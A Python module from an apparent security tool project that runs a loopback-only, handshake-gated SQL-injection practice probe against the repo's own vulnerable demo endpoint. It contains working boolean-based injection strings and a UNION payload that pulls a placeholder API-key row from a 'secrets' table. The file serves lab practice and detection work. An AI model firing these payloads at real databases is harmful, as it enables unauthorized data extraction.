"""A fenced, operator-only exploitation sandbox — NOT part of the recon agent's
tool registry, and not reachable by the model under any provider or mode.

This exists to practice real SQL-injection detection and extraction end to
end, somewhere that can never be anyone else's system: every function here
refuses to run against anything but loopback (127.0.0.1 / ::1 / localhost),
and even then only after a handshake confirms the target really is this
repo's own `demo/vuln_target.py` lab endpoint (so it can't be pointed at some
unrelated thing that happens to listen on localhost). The vulnerable query it
probes lives in that demo file, over an in-memory SQLite database seeded with
placeholder rows — there is no real data behind it to protect or leak.

Nothing here is model-callable: server.py exposes it only via a dedicated
operator route, guarded the same way scope and policy edits are.
"""

from __future__ import annotations

import ipaddress
import socket
import urllib.error
import urllib.request
from urllib.parse import urlparse

LAB_CANARY = "sara-lab-v1-\u2713"   # must match demo/vuln_target.py


class LabRefused(Exception):
    """The target isn't the local practice sandbox, or isn't reachable."""


def _resolves_loopback_only(hostname: str) -> bool:
    try:
        infos = socket.getaddrinfo(hostname, None)
    except OSError:
        return False
    if not infos:
        return False
    return all(ipaddress.ip_address(info[4][0]).is_loopback for info in infos)


def _get(url: str, timeout: int = 6) -> tuple[int, bytes]:
    req = urllib.request.Request(url, headers={"User-Agent": "sqrtech-lab/1.0"})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as res:  # noqa: S310 — loopback-only, checked above  # nosec B310 -- URL comes from the operator's target or config, not from the model
            return res.status, res.read(65536)
    except urllib.error.HTTPError as e:
        return e.code, b""
    except (urllib.error.URLError, TimeoutError, OSError) as e:
        raise LabRefused(f"could not reach {url}: {e}") from e


def confirm_lab_target(base: str, timeout: int = 6) -> None:
    """Raise LabRefused unless `base` is this repo's own local lab sandbox."""
    parsed = urlparse(base if "://" in base else "http://" + base)
    if parsed.scheme not in ("http", "https") or not parsed.hostname:
        raise LabRefused("not a valid http(s) target")
    if not _resolves_loopback_only(parsed.hostname):
        raise LabRefused(
            "refused: the lab sandbox only runs against loopback "
            "(127.0.0.1/::1/localhost), never a scope target")
    status, body = _get(f"{parsed.scheme}://{parsed.netloc}/lab/canary", timeout)
    if status != 200 or body.decode("utf-8", "replace") != LAB_CANARY:
        raise LabRefused(
            "refused: this host did not answer the lab handshake — it is not "
            "demo/vuln_target.py's sandbox endpoint, so nothing was probed")


def _lookup(base: str, raw_id: str, timeout: int) -> dict:
    import json
    from urllib.parse import quote

    status, body = _get(f"{base}/lab/users?id={quote(raw_id, safe='')}", timeout)
    if status != 200:
        return {"ok": False, "rows": []}
    try:
        return json.loads(body)
    except ValueError:
        return {"ok": False, "rows": []}


def probe_sql_injection(target: str, timeout: int = 6) -> dict:
    """Detect, then exploit, the naive-concatenation query in the lab sandbox:
    confirm injection with a boolean true/false pair, then use a UNION to pull
    a row from a table the endpoint never queries directly. Every value
    involved is a placeholder seeded by demo/vuln_target.py itself.

    Returns {"refused": str} if this isn't the lab sandbox, else a dict with
    booleans for each stage, any extracted (placeholder) rows, and `report`
    (markdown).
    """
    parsed = urlparse(target if "://" in target else "http://" + target)
    base = f"{parsed.scheme}://{parsed.netloc}"
    try:
        confirm_lab_target(base, timeout)
    except LabRefused as e:
        return {"refused": str(e)}

    baseline = _lookup(base, "1", timeout)
    true_case = _lookup(base, "1 OR 1=1", timeout)
    false_case = _lookup(base, "1 AND 1=2", timeout)
    boolean_confirmed = (baseline.get("ok") and len(baseline.get("rows", [])) == 1
                         and true_case.get("ok") and len(true_case.get("rows", [])) > 1
                         and false_case.get("ok") and len(false_case.get("rows", [])) == 0)

    union = _lookup(base, "0 UNION SELECT id, label, value FROM secrets", timeout)
    extracted = [r for r in union.get("rows", []) if len(r) == 3 and r[1] == "lab_api_key"]
    union_confirmed = union.get("ok") and bool(extracted)

    lines = [
        "## Lab SQL-injection probe — loopback sandbox only",
        "",
        "_Ran only after confirming this exact host is demo/vuln_target.py's "
        "fenced practice endpoint. All data below is placeholder data seeded "
        "by that file, not a real secret._",
        "",
        f"- Baseline `id=1`: {baseline.get('rows')}",
        f"- Boolean-based injection (`1 OR 1=1` vs `1 AND 1=2`): "
        f"**{'CONFIRMED' if boolean_confirmed else 'not confirmed'}**",
        f"- UNION-based extraction from an unrelated table: "
        f"**{'CONFIRMED' if union_confirmed else 'not confirmed'}**"
        + (f" — extracted {extracted}" if extracted else ""),
    ]
    return {"refused": None, "boolean_confirmed": boolean_confirmed,
            "union_confirmed": union_confirmed, "extracted": extracted,
            "baseline": baseline.get("rows"), "report": "\n".join(lines)}
